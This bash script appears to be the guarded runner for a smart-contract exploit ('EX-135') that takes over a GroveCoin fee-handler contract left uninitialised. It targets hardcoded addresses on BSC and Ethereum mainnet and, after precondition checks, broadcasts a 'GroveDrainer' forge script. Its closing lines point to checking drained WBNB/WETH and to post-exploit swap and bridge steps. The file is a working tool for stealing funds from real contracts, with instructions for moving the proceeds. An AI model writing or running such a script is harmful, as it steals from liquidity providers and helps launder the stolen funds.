#!/usr/bin/env bash
# Guarded runner for EX-135 (GroveCoin GRVSFeeHandler uninitialized takeover).
# Default mode = local dry-run/simulation only. No signing/broadcast without --broadcast
# AND CONFIRM_BROADCAST=YES_I_UNDERSTAND_BROADCAST.
set -euo pipefail
cd "$(dirname "$0")"

: "${RPC_URL:?set RPC_URL to target-chain RPC (for broadcast use a private RPC; env only)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env (never passed on the command line)}"

CHAIN_ID=$(cast chain-id --rpc-url "$RPC_URL")
case "$CHAIN_ID" in
  56)
    FH=0xc82F2128Dca5Ba8cd31580D6F4D1dEFA2bC1F07d
    EXPECTED_CODEHASH=0xc1ecf4753c6d8a3e518add64c1c6dd28a5bad4c2edb75cbe0e0b8ef23ff38921
    LPS=(0xE27f915A8A9cA6c31B193311AE76B8738b926D17 0x780F5Dd5F99f521a7a1eeb07764a7685bc27672f 0xdB779F25f9F3CB53FAf077536582bFDf9ff86248)
    MIN_LPS=(167198814421633 4384683476 17953574733)
    MAX_GAS_WEI=1000000000
    ;;
  1)
    FH=0xc272b6AE4aD34a6fd0349cA7D102EaD5c9193f51
    EXPECTED_CODEHASH=0x9c6edad25a5d548b58f58a080ebd86302adab8cb9d519e3d14de6dc130816e61
    LPS=(0xDf8ef8a76C33B4F259bb72241A8697e307548C8b)
    MIN_LPS=(5801752346783)
    MAX_GAS_WEI=30000000000
    ;;
  *)
    echo "ABORT: unsupported chain id $CHAIN_ID (expected 56 BSC or 1 Ethereum)"; exit 2 ;;
esac

# 1) Code must be the verified, immutable GRVSFeeHandler implementation.
CODE=$(cast code "$FH" --rpc-url "$RPC_URL")
CODEHASH=$(cast keccak "$CODE")
if [ "$CODEHASH" != "$EXPECTED_CODEHASH" ]; then
  echo "ABORT: fee handler codehash mismatch: got $CODEHASH expected $EXPECTED_CODEHASH"; exit 3
fi

# 2) Must still be uninitialized (owner == 0).
OWNER=$(cast call "$FH" "owner()(address)" --rpc-url "$RPC_URL")
if [ "$OWNER" != "0x0000000000000000000000000000000000000000" ]; then
  echo "ABORT: fee handler already initialized, owner=$OWNER"; exit 4
fi

# 3) Fee-handler LP balances must still be at least the recorded baseline.
i=0
for LP in "${LPS[@]}"; do
  BAL=$(cast call "$LP" "balanceOf(address)(uint256)" "$FH" --rpc-url "$RPC_URL" | awk '{print $1}')
  MIN=${MIN_LPS[$i]}
  if [ -z "${BAL:-}" ] || ! [[ "$BAL" =~ ^[0-9]+$ ]] || [ "$BAL" -lt "$MIN" ]; then
    echo "ABORT: LP balance below baseline for $LP: got ${BAL:-0} expected >= $MIN"; exit 5
  fi
  i=$((i+1))
done

GAS_PRICE=$(cast gas-price --rpc-url "$RPC_URL")
if [ "$GAS_PRICE" -gt "$MAX_GAS_WEI" ]; then
  echo "ABORT: gas price $GAS_PRICE wei exceeds safety cap $MAX_GAS_WEI wei"; exit 6
fi
echo "PRECHECK OK chain=$CHAIN_ID feeHandler=$FH codehash=$CODEHASH owner=0 gasPriceWei=$GAS_PRICE"

if [ "${1:-}" = "--broadcast" ]; then
  if [ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND_BROADCAST" ]; then
    echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_BROADCAST to broadcast"; exit 7
  fi
  echo "BROADCASTING single atomic GroveDrainer deployment tx..."
  forge script script/Exploit.s.sol:GroveDrainerScript --rpc-url "$RPC_URL" --broadcast -vvv
  echo "Broadcast complete. Check the Drained event / broadcaster WBNB (BSC) or WETH (ETH) balance."
  echo "Then follow broadcast/README.md post-exploit swap/bridge steps manually; no approvals left afterwards."
else
  echo "SIMULATING (no --broadcast)..."
  forge script script/Exploit.s.sol:GroveDrainerScript --rpc-url "$RPC_URL" -vvvv
  echo "Dry-run complete (no transaction sent). To broadcast: CONFIRM_BROADCAST=YES_I_UNDERSTAND_BROADCAST ./run.sh --broadcast"
fi
